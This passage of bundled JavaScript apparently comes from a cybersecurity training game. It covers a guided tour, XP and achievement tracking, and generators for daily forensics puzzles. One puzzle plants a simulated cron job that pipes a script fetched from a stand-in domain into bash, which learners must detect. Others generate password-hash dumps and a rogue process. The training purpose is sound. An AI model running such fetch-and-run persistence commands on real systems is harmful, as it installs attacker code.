        ...lab,
        target: () => el("#bar .ws"),
        say: "One screen is not enough, so you have workspaces. The lab keeps its flag board on the second one.",
        allow: ["ws"],
        task: `Click workspace <b>2</b>, or press ${kbd("Super", "2")}`,
        done: () => wm2.cur === 1,
        show: () => wm2.goWs(1)
      },
      {
        ready: () => S()?.kind === "sandbox" && wm2.cur === 1 && !!winOf("Flags"),
        before: () => {
          if (S()?.kind !== "sandbox" || !wm2.wss[1].some((w) => w.app.title === "Flags")) api.lab();
          wm2.goWs(1);
        },
        target: () => winOf("Flags"),
        say: () => `Flags are proof that you got in. This lab hides ${S().targets.length} of them. When you find one, hand it in with ${code("submit")} and it lights up here.`
      },
      { target: () => wm2.themes.open ? el("#themes .box") : wm2.themes.btn, say: "You will spend hours in here, so make it easy on your eyes. Open <b>Theme</b> and try a few colors. Press Continue when one suits you.", after: () => wm2.themes.hide() },
      {
        target: () => el("#bar .logo"),
        say: "Everything else opens from the launcher. Remember this shortcut more than any other.",
        allow: ["launcher"],
        task: `Press ${kbd("Ctrl", "Space")}, or click my crest`,
        done: () => el("#launch").classList.contains("show"),
        show: () => wm2.showLauncher()
      },
      {
        ready: () => el("#launch").classList.contains("show"),
        before: () => {
          wm2.goWs(0);
          wm2.showLauncher();
        },
        target: () => el("#launch .box"),
        say: "Type a few letters to filter, or pick from the list. Open the missions.",
        allow: ["run:Missions"],
        task: "Choose <b>Missions</b>",
        done: () => !!winOf("Missions"),
        show: () => {
          wm2.hideLauncher();
          api.missions();
        }
      },
      { ...picker, target: () => winOf("Missions"), scroll: () => el(".browser"), say: () => `Missions are grouped by skill: ${list(TRACKS)}. The dots show how hard each one is. If you are new, start at the top and work down.` },
      {
        ...picker,
        target: card2,
        say: "This is the first one. It teaches you to move around a machine, and everything after it builds on that.",
        task: "Click the mission to start it",
        done: () => S()?.mission?.id === (card2()?.dataset.id || "term-1"),
        show: () => api.mission("term-1")
      },
      { ...inMission, target: () => winOf("Lesson"), say: `On the left is your briefing and the steps. A step ticks itself off once you have really done it. If you are stuck, ${code("Show hint")} gives you a push.` },
      {
        ...inMission,
        target: () => winOf("Terminal"),
        say: "Take the first step now. See which folder you are in, then list what is inside it.",
        task: `Run ${code("pwd")}, then ${code("ls")}`,
        done: () => S()?.stepDone(0),
        show: async () => {
          await type("pwd");
          await new Promise((r) => setTimeout(r, 700));
          await type("ls");
        },
        typing: true
      },
      { ...inMission, target: () => null, say: "Later, open <b>Live defense</b> from the launcher. An attacker comes at your network in real time and you have to stop them. Learn first. Then face that." },
      { ...inMission, target: () => winOf("Lesson"), last: true, say: "You know enough to start. Finish this mission, then take the next. I will be watching the network." }
    ];
  }
  var Tour = class {
    constructor(api) {
      this.api = api;
      this.wm = api.wm;
      this.i = -1;
      this.box = null;
      this.sideNow = null;
      if (api.session()?.kind !== "sandbox") api.lab();
      this.wm.goWs(0);
      this.steps = steps(api);
      this.wm.gate = (a) => {
        const s2 = this.cur;
        if (!s2) return false;
        const ok2 = (s2.allow || []).includes(a);
        if (!ok2 && a.startsWith("run:")) this.nudge();
        return ok2;
      };
      this.knight = new Knight({ width: 330 });
      this.dims = [0, 1, 2, 3].map(() => h("div", { class: "td" }));
      this.ring = h("div", { class: "tring" });
      this.text = h("p", { class: "tsay", "aria-live": "polite" });
      this.task = h("div", { class: "ttask" });
      this.pips = h("div", { class: "tpips", "aria-hidden": "true" }, ...this.steps.map(() => h("i")));
      this.nextBtn = h("button", { class: "kbtn main", onclick: () => this.next() }, "Continue");
      this.showBtn = h("button", { class: "kbtn", onclick: () => {
        this.showBtn.disabled = true;
        this.cur.show();
      } }, "Show me");
      this.plate = h(
        "div",
        { class: "tplate", role: "dialog", "aria-label": "Arch Knight tour", onclick: (e) => {
          if (e.target.tagName !== "BUTTON") this.line?.finish();
          this.refocus();
        } },
        h("div", { class: "thead" }, h("div", { class: "kname" }, "Arch Knight"), h("button", { class: "tskip", onclick: () => this.end(false) }, "Skip tour")),
        this.text,
        this.task,
        h("div", { class: "tfoot" }, this.pips, this.showBtn, this.nextBtn)
      );
      this.figure = h("div", { class: "tstage dark" }, this.knight.node);
      this.stage = h("div", { class: "tstage" }, this.plate);
      this.back = h("div", { class: "tback" }, this.figure);
      this.root = h("div", { id: "tour" }, ...this.dims, this.back, this.ring, this.stage);
      document.body.append(this.root);
      this.knight.pose({ spread: 0.15 }).enter();
      this.knight.onFrame((dt) => this.frame(dt));
      this.poll = setInterval(() => this.check(), 160);
      this.next();
    }
    get cur() {
      return this.steps[this.i];
    }
    next() {
      if (this.ended || this.moving) return;
      if (this.i === this.steps.length - 1) return this.end(true);
      this.cur?.after?.();
      this.i++;
      const s2 = this.cur;
      this.ok = false;
      s2.before?.();
      this.pips.childNodes.forEach((p, n) => {
        p.className = n < this.i ? "past" : n === this.i ? "now" : "";
      });
      this.line?.stop();
      this.knight.speak(true);
      this.line = typeLine(this.text, typeof s2.say === "function" ? s2.say() : s2.say, { onEnd: () => this.knight.speak(false) });
      this.task.className = "ttask" + (s2.task ? " on" : "");
      this.task.innerHTML = s2.task ? `<span class="tbox"></span><span>${s2.task}</span>` : "";
      this.nextBtn.style.display = s2.task ? "none" : "";
      this.nextBtn.textContent = s2.last ? "Start the mission" : "Continue";
      this.showBtn.style.display = s2.task ? "" : "none";
      this.showBtn.disabled = false;
      if (s2.scroll) this.pan(s2.scroll());
      else if (s2.target) s2.target()?.scrollIntoView?.({ block: "nearest" });
      this.place();
      this.refocus();
    }
    /* run down the list and back, so the player sees that there is more below */
    pan(node) {
      if (!node || node.scrollHeight <= node.clientHeight + 4) return;
      const far = node.scrollHeight - node.clientHeight, at = this.i, t0 = performance.now(), dur = Math.min(5200, 1800 + far * 1.5);
      const go = (t2) => {
        if (this.ended || this.i !== at) {
          node.scrollTop = 0;
          return;
        }
        const p = Math.min(1, (t2 - t0) / dur);
        node.scrollTop = far * Math.sin(p * Math.PI) ** 2;
        if (p < 1) requestAnimationFrame(go);
      };
      requestAnimationFrame(go);
    }
    refocus() {
      const s2 = this.cur;
      if (!s2 || this.ended) return;
      if (!s2.task) this.nextBtn.focus({ preventScroll: true });
      else if (s2.typing) this.api.session()?.terms[0]?.focus();
      else if (el("#launch").classList.contains("show")) this.wm.lInput.focus();
      else document.activeElement?.blur();
    }
    nudge() {
      this.task.classList.remove("nudge");
      void this.task.offsetWidth;
      this.task.classList.add("nudge");
    }
    check() {
      const s2 = this.cur;
      if (!s2 || this.moving || this.ended) return;
      this.place();
      if (s2.done?.()) {
        this.moving = true;
        this.task.classList.add("ok");
        this.line?.finish();
        this.knight.flare();
        setTimeout(() => {
          this.moving = false;
          this.next();
        }, 950);
      } else if (s2.ready && !s2.ready()) {
        s2.before();
        this.refocus();
      }
    }
    rect() {
      const t2 = this.cur?.target?.();
      if (!t2) return null;
      const r = t2.getBoundingClientRect(), p = 5;
      return { x: Math.max(0, r.left - p), y: Math.max(0, r.top - p), r: Math.min(innerWidth, r.right + p), b: Math.min(innerHeight, r.bottom + p) };
    }
    /* stand on the side with the most room, and turn towards what is being explained */
    place() {
      const r = this.rect();
      const mid = r ? (r.x + r.r) / 2 : innerWidth;
      const wide = r && r.r - r.x > innerWidth * 0.7;
      const side = !r ? "mid" : wide || mid < innerWidth / 2 ? "right" : "left";
      if (side !== this.sideNow) {
        this.sideNow = side;
        this.stage.dataset.side = this.figure.dataset.side = side;
        this.knight.flare(0.7);
      }
      const w = Math.max(270, Math.min(360, innerHeight * 0.42));
      if (Math.abs(w - this.knight.width) > 1) this.knight.resize(w);
      this.knight.pose({ look: side === "right" ? -1 : side === "left" ? 1 : 0, left: side === "right" ? 1 : 0, right: side === "left" ? 1 : 0, spread: side === "mid" ? 0.7 : 0.15 });
    }
    frame(dt) {
      if (this.ended) return;
      if (innerWidth + innerHeight !== this.size) {
        this.size = innerWidth + innerHeight;
        this.place();
      }
      const goal = this.rect() || { x: innerWidth / 2, y: innerHeight / 2, r: innerWidth / 2, b: innerHeight / 2 };
      this.box ||= { x: 0, y: 0, r: innerWidth, b: innerHeight };
      const k = matchMedia("(prefers-reduced-motion: reduce)").matches ? 1 : 1 - Math.exp(-dt * 9), b = this.box;
      for (const n in goal) {
        b[n] += (goal[n] - b[n]) * k;
        if (Math.abs(goal[n] - b[n]) < 0.4) b[n] = goal[n];
      }
      const set = (e, x2, y2, r2, m3) => Object.assign(e.style, { left: x2 + "px", top: y2 + "px", width: Math.max(0, r2 - x2) + "px", height: Math.max(0, m3 - y2) + "px" });
      const [T, L2, R, B] = this.dims, W2 = innerWidth, H2 = innerHeight;
      const x = Math.round(b.x), y = Math.round(b.y), r = Math.round(b.r), m2 = Math.round(b.b);
      set(T, 0, 0, W2, y);
      set(L2, 0, y, x, m2);
      set(R, r, y, W2, m2);
      set(B, 0, m2, W2, H2);
      set(this.ring, x, y, r, m2);
      this.back.style.clipPath = `path(evenodd,"M0 0H${W2}V${H2}H0ZM${x} ${y}V${m2}H${r}V${y}Z")`;
      this.figure.style.paddingBottom = this.plate.offsetHeight - 74 + "px";
      this.ring.style.opacity = this.cur?.target?.() ? 1 : 0;
    }
    end(all) {
      if (this.ended) return;
      this.ended = true;
      clearInterval(this.poll);
      this.line?.stop();
      this.knight.flare().leave();
      this.root.classList.add("out");
      finish(this.api, all);
      this.api.session()?.terms[0]?.focus();
      setTimeout(() => {
        this.knight.dispose();
        this.root.remove();
      }, 650);
    }
  };

  // src/progress/xp.js
  var SAVE_KEY = "bp-progress";
  var RANKS = [
    { name: "Initiate", at: 0 },
    { name: "Scout", at: 100 },
    { name: "Operative", at: 400 },
    { name: "Breaker", at: 900 },
    { name: "Infiltrator", at: 1600 },
    { name: "Sentinel", at: 2600 },
    { name: "Vanguard", at: 4e3 },
    { name: "Warden", at: 6e3 },
    { name: "Shadow Knight", at: 8500 },
    { name: "Arch Knight", at: 12e3 }
  ].map((r, i) => ({ ...r, tier: i }));
  function rankFor(xp) {
    let r = RANKS[0];
    for (const x of RANKS) if (xp >= x.at) r = x;
    const next = RANKS[r.tier + 1] || null;
    return { ...r, next, into: xp - r.at, span: next ? next.at - r.at : 0, pct: next ? (xp - r.at) / (next.at - r.at) : 1 };
  }
  var XP = {
    mission: (m2, level) => (50 + 50 * (m2?.level || 1)) * (level === "expert" ? 1.5 : 1),
    chapter: (level) => level === "expert" ? 300 : 200,
    campaign: 500,
    flag: 30,
    liveFirst: 200,
    liveDaily: 40,
    daily: (streak) => 75 + 10 * Math.min(Math.max(streak - 1, 0), 7)
  };
  var p22 = (n) => String(n).padStart(2, "0");
  var dayKey = (d = /* @__PURE__ */ new Date()) => `${d.getFullYear()}-${p22(d.getMonth() + 1)}-${p22(d.getDate())}`;
  var dayNum = (key) => {
    const [y, m2, d] = key.split("-").map(Number);
    return Math.round(Date.UTC(y, m2 - 1, d) / 864e5);
  };
  var keyOfNum = (n) => new Date(n * 864e5).toISOString().slice(0, 10);
  function streakOf(days, today) {
    let n = dayNum(today);
    if (!days[keyOfNum(n)]) n--;
    let s2 = 0;
    while (days[keyOfNum(n)]) {
      s2++;
      n--;
    }
    return s2;
  }
  function bestStreak(days) {
    let best = 0, run = 0, prev = null;
    for (const n of Object.keys(days).map(dayNum).sort((a, b) => a - b)) {
      run = prev !== null && n === prev + 1 ? run + 1 : 1;
      prev = n;
      best = Math.max(best, run);
    }
    return best;
  }
  var count = (id, icon2, name, desc, xp, get2, need) => ({ id, icon: icon2, name, desc, xp, progress: (c3) => [Math.min(get2(c3), need), need] });
  function achievementsFor(missions, tracks) {
    const deep = missions.filter((m2) => m2.level >= 4).map((m2) => m2.id);
    return [
      count("first-blood", "target", "First blood", "Complete your first mission.", 25, (c3) => c3.done.size, 1),
      count("missions-5", "book", "Field tested", "Complete 5 missions.", 50, (c3) => c3.done.size, 5),
      count("missions-15", "book", "Hardened", "Complete 15 missions.", 100, (c3) => c3.done.size, 15),
      count("missions-30", "book", "Veteran", "Complete 30 missions.", 200, (c3) => c3.done.size, 30),
      count("deep-end", "swords", "Deep end", "Complete a mission of level 4 or higher.", 50, (c3) => deep.filter((i) => c3.done.has(i)).length, 1),
      ...tracks.map((t2) => {
        const ids = missions.filter((m2) => m2.track === t2).map((m2) => m2.id);
        return ids.length ? count("track-" + t2.toLowerCase().replace(/\W+/g, "-"), "shield", `${t2} cleared`, `Complete every ${t2} mission.`, 100, (c3) => ids.filter((i) => c3.done.has(i)).length, ids.length) : null;
      }).filter(Boolean),
      count("flag-1", "flag", "Trespasser", "Capture a flag in TAyriBox free-play.", 25, (c3) => c3.stat("flags"), 1),
      count("flag-all", "flag", "Clean sweep", "Capture every TAyriBox flag in one run.", 150, (c3) => c3.stat("sweeps"), 1),
      count("live-win", "shield", "Held the line", "Win a live defense.", 50, (c3) => c3.stat("liveWins"), 1),
      count("live-early", "shield", "Never got in", "Win a live defense before the attacker logs in.", 100, (c3) => c3.stat("liveClean"), 1),
      count("live-5", "swords", "Standing watch", "Win 5 live defenses.", 100, (c3) => c3.stat("liveWins"), 5),
      count("daily-1", "day", "Reporting in", "Solve a daily challenge.", 25, (c3) => Object.keys(c3.days).length, 1),
      count("daily-clean", "day", "One shot", "Solve a daily challenge on the first answer.", 25, (c3) => Object.values(c3.days).filter((d) => d.tries === 1).length, 1),
      count("daily-fast", "day", "Under pressure", "Solve a daily challenge in under 2 minutes.", 50, (c3) => Object.values(c3.days).filter((d) => d.secs < 120).length, 1),
      count("streak-3", "flame", "Three in a row", "Reach a 3 day streak.", 50, (c3) => bestStreak(c3.days), 3),
      count("streak-7", "flame", "Full week", "Reach a 7 day streak.", 100, (c3) => bestStreak(c3.days), 7),
      count("streak-30", "flame", "Sworn in", "Reach a 30 day streak.", 300, (c3) => bestStreak(c3.days), 30),
      count("daily-25", "day", "Regular", "Solve 25 daily challenges.", 150, (c3) => Object.keys(c3.days).length, 25)
    ];
  }
  var obj = (x) => x && typeof x === "object" && !Array.isArray(x) ? x : {};
  var num = (x) => Number.isFinite(x) && x > 0 ? x : 0;
  var Progression = class {
    /* done: the live Set of completed mission ids, owned by the app */
    constructor({ storage, missions, tracks, done, now = () => /* @__PURE__ */ new Date() }) {
      Object.assign(this, { storage, missions, done, now });
      this.subs = /* @__PURE__ */ new Set();
      this.achievements = achievementsFor(missions, tracks);
      let raw = {};
      try {
        raw = obj(JSON.parse(storage.getItem(SAVE_KEY) || "{}"));
      } catch {
      }
      this.isNew = !raw.v;
      const awards = {};
      for (const [k, v] of Object.entries(obj(raw.awards))) if (num(v)) awards[k] = v;
      const days = {};
      for (const [k, v] of Object.entries(obj(raw.days))) if (/^\d{4}-\d\d-\d\d$/.test(k)) days[k] = { secs: num(v?.secs), tries: num(v?.tries) || 1 };
      this.s = { ...raw, v: 1, awards, days, stats: obj(raw.stats), got: obj(raw.got) };
      const before = this.xp;
      for (const id of done) this.s.awards["mission:" + id] ??= XP.mission(missions.find((m2) => m2.id === id));
      this.check(true);
      this.recovered = this.xp - before;
      this.save();
    }
    on(fn) {
      this.subs.add(fn);
      return () => this.subs.delete(fn);
    }
    emit(e) {
      for (const f2 of [...this.subs]) f2(e);
    }
    save() {
      try {
        this.storage.setItem(SAVE_KEY, JSON.stringify(this.s));
      } catch {
      }
    }
    get xp() {
      return Object.values(this.s.awards).reduce((a, b) => a + b, 0);
    }
    get rank() {
      return rankFor(this.xp);
    }
    get days() {
      return this.s.days;
    }
    get today() {
      return dayKey(this.now());
    }
    get streak() {
      return streakOf(this.s.days, this.today);
    }
    /* the streak as it would stand once `day` is solved */
    streakIf(day) {
      return streakOf({ ...this.s.days, [day]: {} }, day);
    }
    get best() {
      return bestStreak(this.s.days);
    }
    stat(k) {
      return num(this.s.stats[k]);
    }
    bump(k) {
      this.s.stats[k] = this.stat(k) + 1;
    }
    has(id) {
      return !!this.s.got[id];
    }
    /* returns the XP actually gained (0 when this key was already worth as much) */
    award(key, xp, label = "") {
      const had = num(this.s.awards[key]), gained = Math.max(0, Math.round(num(xp)) - had);
      const old = this.rank.tier;
      if (gained) {
        this.s.awards[key] = had + gained;
        this.emit({ type: "xp", gained, label, key });
      }
      this.check();
      this.save();
      if (this.rank.tier > old) this.emit({ type: "rank", rank: this.rank });
      return gained;
    }
    check(quiet = false) {
      for (const a of this.achievements) {
        if (this.has(a.id)) continue;
        const [n, of] = a.progress(this);
        if (n < of) continue;
        this.s.got[a.id] = this.now().getTime();
        this.s.awards["ach:" + a.id] = a.xp;
        if (!quiet) this.emit({ type: "achievement", a });
      }
    }
    /* ---- things the app reports ---- */
    mission(m2, level) {
      return this.award("mission:" + m2.id, XP.mission(m2, level), m2.title);
    }
    chapter(id, level) {
      return this.award("chapter:" + id, XP.chapter(level), "Campaign chapter");
    }
    campaign() {
      return this.award("campaign", XP.campaign, "Campaign complete");
    }
    flag(name) {
      this.bump("flags");
      return this.award("flag:" + name, XP.flag, name);
    }
    sweep() {
      this.bump("sweeps");
      return this.award("sweep", 0);
    }
    live({ win, clean: clean2 }) {
      if (!win) return 0;
      this.bump("liveWins");
      if (clean2) this.bump("liveClean");
      return this.s.awards["live:first"] ? this.award("live:" + this.today, XP.liveDaily, "Live defense") : this.award("live:first", XP.liveFirst, "Live defense");
    }
    /* day is the date the puzzle belongs to, even if it is solved after midnight */
    daily(day, { secs, tries }) {
      if (this.s.days[day]) return 0;
      this.s.days[day] = { secs: Math.round(secs), tries };
      return this.award("daily:" + day, XP.daily(streakOf(this.s.days, day)), "Daily challenge");
    }
  };

  // src/progress/rng.js
  function seedOf(s2) {
    let h2 = 2166136261;
    for (const ch of String(s2)) {
      h2 ^= ch.charCodeAt(0);
      h2 = Math.imul(h2, 16777619);
    }
    return h2 >>> 0;
  }
  var Rng = class {
    constructor(seed) {
      this.a = seedOf(seed);
    }
    next() {
      let t2 = this.a = this.a + 1831565813 | 0;
      t2 = Math.imul(t2 ^ t2 >>> 15, 1 | t2);
      t2 = t2 + Math.imul(t2 ^ t2 >>> 7, 61 | t2) ^ t2;
      return ((t2 ^ t2 >>> 14) >>> 0) / 4294967296;
    }
    int(a, b) {
      return a + Math.floor(this.next() * (b - a + 1));
    }
    pick(a) {
      return a[this.int(0, a.length - 1)];
    }
    shuffle(a) {
      const o = [...a];
      for (let i = o.length - 1; i > 0; i--) {
        const j = this.int(0, i);
        [o[i], o[j]] = [o[j], o[i]];
      }
      return o;
    }
    some(a, n) {
      return this.shuffle(a).slice(0, n);
    }
  };

  // src/progress/daily.js
  var PEOPLE2 = "nora sam mira deploy alice victor lena omar ruth ivan tess hugo dana felix priya jonas marta kenji elin pavel".split(" ");
  var HOSTS = "web mail files db build git vpn wiki print cache queue proxy metrics backup".split(" ");
  var CODE = "granite ember hollow raven iron cinder marrow talon obsidian frost anvil thorn slate vesper gallow basalt".split(" ");
  var p23 = (n) => String(n).padStart(2, "0");
  var outside = (r) => `${r.pick(["203.0.113", "198.51.100", "192.0.2"])}.${r.int(20, 240)}`;
  var uniq = (n, make) => {
    const s2 = /* @__PURE__ */ new Set();
    while (s2.size < n) s2.add(make());
    return [...s2];
  };
  var clock = (s2) => `${p23(Math.floor(s2 / 3600) % 24)}:${p23(Math.floor(s2 / 60) % 60)}:${p23(s2 % 60)}`;
  var code2 = (r) => `${r.pick(CODE)}-${r.pick(CODE)}-${r.int(100, 999)}`;
  var mine2 = (c3) => ({ c: c3, owner: "learner" });
  var onDesk = (files) => (w) => {
    attacker(w, { files: Object.fromEntries(Object.entries(files).map(([k, v]) => ["/home/learner/" + k, mine2(v)])) });
    return { host: "tayri", user: "learner" };
  };
  var onSoc = (setup) => (w) => {
    const h2 = soc(w);
    setup(h2, w);
    return { host: "soc", user: "analyst" };
  };
  var MON2 = "Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec".split(" ");
  var KINDS = {
    refused(r, day) {
      const [, m2, d] = day.split("-"), date = `${d}/${MON2[m2 - 1]}/${day.slice(0, 4)}`;
      const [bad, loud, ...rest] = uniq(7, () => outside(r));
      const V = r.pick([{ st: 403, path: ["/admin", "/admin/users", "/backup", "/private"], what: "was turned away with a **403**" }, { st: 401, path: ["/login", "/api/token", "/api/session"], what: "failed to sign in, a **401**," }, { st: 404, path: ["/old", "/.git", "/test.php", "/wp-login.php", "/config.bak"], what: "asked for pages that do not exist, a **404**," }]);
      const L2 = [];
      const hit = (ip, st, path) => L2.push([ip, st, path]);
      const n = r.int(17, 26);
      for (let i = 0; i < n; i++) hit(bad, V.st, r.pick(V.path));
      for (let i = 0; i < n + r.int(15, 25); i++) hit(loud, 200, r.pick(["/", "/products", "/reviews", "/search?q=rope"]));
      for (const ip of [loud, ...rest]) {
        for (let i = r.int(2, 9); i > 0; i--) hit(ip, V.st, r.pick(V.path));
        for (let i = r.int(3, 9); i > 0; i--) hit(ip, 200, r.pick(["/", "/products", "/reviews"]));
      }
      let t2 = r.int(2e4, 6e4);
      const log = r.shuffle(L2).map(([ip, st, path]) => `${ip} - - [${date}:${clock(t2 += r.int(1, 40))} +0000] "GET ${path} HTTP/1.1" ${st} ${r.int(120, 990)}`).join("\n") + "\n";
      return {
        title: "The one who kept knocking",
        skill: "Log reading",
        tools: ["grep", "awk", "sort", "uniq"],
        answer: bad,
        form: "an IP address",
        brief: `\`access.log\` in your home folder holds a slice of today's web traffic. Most of it is honest. One visitor ${V.what} far more often than anyone else.

The busiest visitor overall is not the one you want.`,
        ask: `Which IP address got the most ${V.st} answers?`,
        build: onDesk({ "access.log": log })
      };
    },
    cracked(r) {
      const [algo, fn] = r.pick([["MD5", md52], ["SHA-1", sha12], ["SHA-256", sha2562]]), who = r.some(PEOPLE2, 5), weak2 = r.pick(who), pw = r.pick(WORDS2.slice(30));
      const dump = who.map((u) => `${u}:${fn(u === weak2 ? pw : code2(r) + code2(r))}`).join("\n") + "\n";
      return {
        title: "Five hashes, one mistake",
        skill: "Passwords",
        tools: ["hashid", "john", "hashcat"],
        answer: pw,
        form: "a password",
        brief: `A database leaked and \`dump.txt\` holds five password hashes. Four people chose well. One picked something from the common password list at \`/usr/share/wordlists/common.txt\`.`,
        ask: "What is the weak password?",
        build: onDesk({ "dump.txt": dump })
      };
    },
    layers(r) {
      const hex = (s3) => [...s3].map((c3) => c3.charCodeAt(0).toString(16).padStart(2, "0")).join(""), rot = (s3) => s3.replace(/[a-z]/gi, (c3) => {
        const b = c3 <= "Z" ? 65 : 97;
        return String.fromCharCode((c3.charCodeAt(0) - b + 13) % 26 + b);
      });
      const F = { rot, hex, b64: b64e }, order = r.pick([["rot", "b64"], ["rot", "hex"], ["b64", "hex"], ["hex", "b64"], ["rot", "b64", "hex"], ["rot", "hex", "b64"], ["b64", "b64", "hex"]]);
      const key = code2(r);
      let s2 = `meet at the ${r.pick(["north", "south", "east", "west"])} gate, the passphrase is ${key}`;
      for (const k of order) s2 = F[k](s2);
      return {
        title: "Wrapped twice, or more",
        skill: "Encoding",
        tools: ["base64", "xxd", "tr"],
        answer: key,
        form: "word-word-number",
        brief: `A message was caught on its way out of the network and saved as \`intercept.txt\`. It is not encrypted, only wrapped in ${order.length} layers of encoding. Base64, hex and ROT13 are the usual suspects.

Peel them off one at a time.`,
        ask: "What is the passphrase?",
        build: onDesk({ "intercept.txt": s2 + "\n" })
      };
    },
    oddport(r) {
      const names2 = r.some(HOSTS, 4).map((n) => n + "01"), ports = uniq(4, () => r.int(10001, 64e3)), rogue = r.int(0, 3), svc = r.pick(["telemetry", "sync", "agent", "updater"]);
      const ok2 = names2.map((n, i) => i === rogue ? null : `${n}  ${ports[i]}/tcp  ${svc}`).filter(Boolean).join("\n");
      return {
        title: "A door nobody ordered",
        skill: "Scanning",
        tools: ["nmap"],
        answer: String(ports[rogue]),
        form: "a port number",
        brief: `Four servers live in \`10.10.10.0/24\`. The list of approved high ports is in \`approved.txt\`. One server is listening above port 10000 without being on that list, and a default scan will not look that high.`,
        ask: "Which port is open without approval?",
        build: (w) => {
          const e = onDesk({ "approved.txt": `Approved services above port 10000
${ok2}
` })(w);
          names2.forEach((n, i) => w.addHost({ name: n, ips: [`10.10.10.${20 + i * 10}`], role: "Server", services: [{ name: "ssh" }, { name: svc, product: svc, version: "2.1", port: ports[i] }] }));
          return e;
        }
      };
    },
    stolen(r, day) {
      const bad = outside(r), who = r.some(PEOPLE2, 7), victim = r.pick(who.slice(0, 5)), [, m2, d] = day.split("-");
      const L2 = [];
      const say2 = (u, ip, ok2) => L2.push(`sshd[${r.int(2e3, 9e3)}]: ${ok2 ? "Accepted" : "Failed"} password for ${u} from ${ip} port ${r.int(3e4, 6e4)} ssh2`);
      const from = Object.fromEntries(who.map((u) => [u, `10.10.20.${r.int(20, 200)}`]));
      for (let i = 0; i < 46; i++) {
        say2(r.pick(who.slice(0, 5)), bad, false);
        if (r.next() < 0.35) {
          const u = r.pick(who);
          if (r.next() < 0.3) say2(u, from[u], false);
          say2(u, from[u], true);
        }
        if (i === 37) say2(victim, bad, true);
      }
      let t2 = r.int(3e3, 6e4);
      const log = L2.map((l2) => `${MON2[m2 - 1]} ${String(+d).padStart(2)} ${clock(t2 += r.int(1, 25))} web01 ${l2}`).join("\n") + "\n";
      return {
        title: "Which account fell?",
        skill: "Log reading",
        tools: ["grep", "awk"],
        answer: victim,
        form: "a user name",
        brief: `Someone outside the company spent the night guessing passwords for several accounts. \`auth.log\` has every attempt. Staff always log in from \`10.10.20.x\`.

Most guesses failed. One did not.`,
        ask: "Whose account did the attacker get into?",
        build: onDesk({ "auth.log": log })
      };
    },
    impostor(r) {
      const pid = r.int(2e3, 8900), ip = outside(r), fake = r.pick(["kworker/2:1", "systemd-udevd", "dbus-daemon", "cron -f", "rsyslogd -n"]), dir = r.pick(["/dev/shm/", "/tmp/.X11/", "/var/tmp/.cache/"]);
      return {
        title: "Hiding in plain sight",
        skill: "Processes",
        tools: ["ps", "ss"],
        answer: String(pid),
        form: "a process number",
        brief: `This console is behaving oddly. Something is running that borrowed the name of a normal system process, but it was started from a folder where no system program lives, and it is talking to an address outside the network.`,
        ask: "What is the PID of the impostor?",
        build: onSoc((h2) => {
          const used = /* @__PURE__ */ new Set([pid]);
          const np = () => {
            let n;
            do
              n = r.int(1300, 8900);
            while (used.has(n));
            used.add(n);
            return n;
          };
          for (const [u, c3] of r.shuffle([["root", "/usr/lib/systemd/systemd-udevd"], ["root", "/usr/bin/dbus-daemon --system"], ["root", "/usr/sbin/rsyslogd -n"], ["root", "[kworker/2:1]"], ["analyst", "/usr/bin/python3 /opt/reports/daily.py"], ["analyst", "-bash"], ["www-data", "nginx: worker process"]])) h2.proc(u, c3, { pid: np() });
          const good = np();
          h2.proc("analyst", "/usr/bin/ssh ops@web01", { pid: good });
          h2.conns.push({ pid: good, local: `10.10.20.5:${r.int(4e4, 6e4)}`, peer: "10.10.20.20:22", prog: "ssh" });
          h2.proc(r.pick(["root", "www-data", "analyst"]), dir + fake, { pid, cpu: r.int(3, 40) });
          h2.conns.push({ pid, local: `10.10.20.5:${r.int(4e4, 6e4)}`, peer: `${ip}:${r.pick([443, 4444, 8443, 53])}`, prog: fake.split(/[ /]/)[0] });
        })
      };
    },
    suid(r) {
      const name = r.pick(["logrotate-helper", "sysbackup", "netcheck", "printd", "diskstat", "updatectl", "mailq2"]), dir = r.pick(["/opt/tools", "/usr/local/bin", "/usr/local/lib", "/srv/scripts", "/var/www", "/usr/share/misc"]), path = `${dir}/${name}`;
      return {
        title: "Borrowed crown",
        skill: "Permissions",
        tools: ["find", "ls"],
        answer: path,
        accept: [name],
        form: "a file path",
        brief: `A **SUID** program runs with the rights of its owner, whoever starts it. A few system tools need that: \`sudo\`, \`su\` and \`passwd\`. An attacker left one more behind, owned by root, as a way back in.`,
        ask: "Where is the planted SUID file?",
        build: onSoc((h2) => {
          h2.fs.put(path, `\x7FELF ${name}`, { mode: 2541 });
          for (const n of r.some(["cleanup", "rotate", "sync-time", "healthcheck"], 3)) h2.fs.put(`${dir}/${n}`, `\x7FELF ${n}`, { mode: 493 });
        })
      };
    },
    cronjob(r) {
      const dom = `${r.pick(["cdn", "static", "img", "update"])}-${r.pick(CODE)}.${r.pick(["example", "test"])}`, files = r.some(["logrotate", "backup", "certs", "metrics", "cleanup", "timesync", "reports"], 6), bad = r.int(0, 5);
      const good = ["/usr/local/bin/run-task --quiet", "curl -s http://metrics.tayri.lab/ping", "find /var/log -mtime +30 -delete", "curl -s http://files.tayri.lab/list.txt -o /tmp/list.txt", "systemctl reload nginx"];
      return {
        title: "Every five minutes",
        skill: "Persistence",
        tools: ["ls", "cat", "grep"],
        answer: dom,
        form: "a domain name",
        brief: `A cleaned server keeps getting infected again. Something on it downloads the malware on a schedule. System jobs are kept in \`/etc/cron.d\`, and every address the company owns ends in \`tayri.lab\`.`,
        ask: "Which outside domain does the bad job download from?",
        build: onSoc((h2) => files.forEach((f2, i) => h2.fs.put("/etc/cron.d/" + f2, `# ${f2}
${i === bad ? `*/5 * * * * root curl -s http://${dom}/${r.pick(["x", "i", "run", "init"])}.sh | bash` : `${r.int(0, 59)} ${r.int(0, 23)} * * * root ${r.pick(good)}`}
`)))
      };
    },
    hiddenpath(r) {
      const dirs = r.some(DIRS.filter((d) => /^[a-z]{3,}$/.test(d) && !["login", "logout"].includes(d)), 4), flag = `FLAG{${code2(r)}}`, team = r.pick(["Harbor Freight Ops", "Northline Couriers", "Stillwater Dental", "Kestrel Archive"]);
      return {
        title: "Not on the menu",
        skill: "Web recon",
        tools: ["gobuster", "curl"],
        answer: flag,
        accept: [flag.slice(5, -1)],
        form: "FLAG{...}",
        brief: `The site at \`http://site.tayri.lab\` links to nothing but its home page. The developers left other folders on it and hoped nobody would guess the names. A list of common ones is in \`/usr/share/wordlists/dirs.txt\`.`,
        ask: "What flag is hidden in one of the unlinked folders?",
        build: (w) => {
          const e = onDesk({})(w);
